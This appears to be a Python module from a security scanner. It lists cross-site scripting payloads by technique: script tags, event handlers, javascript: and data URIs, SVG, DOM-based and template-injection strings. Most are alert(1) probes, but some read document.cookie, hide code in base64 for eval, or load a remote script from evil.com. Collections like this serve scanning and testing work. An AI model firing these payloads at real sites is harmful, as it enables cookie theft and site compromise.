"""
XSS Vulnerability Module - Payloads & Techniques

Everything related to Cross-Site Scripting scanning.

Author: V-8 Security Research Team
"""

from typing import List, Dict


PAYLOADS: Dict[str, List[str]] = {
    "script_tags": [
        "<script>alert(1)</script>",
        "<script>alert('XSS')</script>",
        "<script>alert(document.cookie)</script>",
        "<SCRIPT>alert(1)</SCRIPT>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<script src=//evil.com/xss.js></script>",
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
    ],
    "event_handlers": [
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<marquee onstart=alert(1)>",
        "<video src=x onerror=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<iframe onload=alert(1)>",
        "<div onmouseover=alert(1)>hover</div>",
        '<input type="image" src=x onerror=alert(1)>',
    ],
    "javascript_uri": [
        "javascript:alert(1)",
        "javascript:alert(document.cookie)",
        "JaVaScRiPt:alert(1)",
        "javascript://%0aalert(1)",
        "<a href=javascript:alert(1)>click</a>",
        "<iframe src=javascript:alert(1)>",
    ],
    "data_uri": [
        "data:text/html,<script>alert(1)</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    ],
    "svg": [
        "<svg><script>alert(1)</script></svg>",
        "<svg onload=alert(1)>",
        "<svg/onload=alert(1)>",
        '<svg><animate onbegin=alert(1) attributeName=x>',
    ],
    "dom_based": [
        "#<script>alert(1)</script>",
        "'><script>alert(1)</script>",
        '"><script>alert(1)</script>',
        "'-alert(1)-'",
    ],
    "template_literals": [
        "${alert(1)}",
        "{{constructor.constructor('alert(1)')()}}",
    ],
}


def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result


def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])


__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
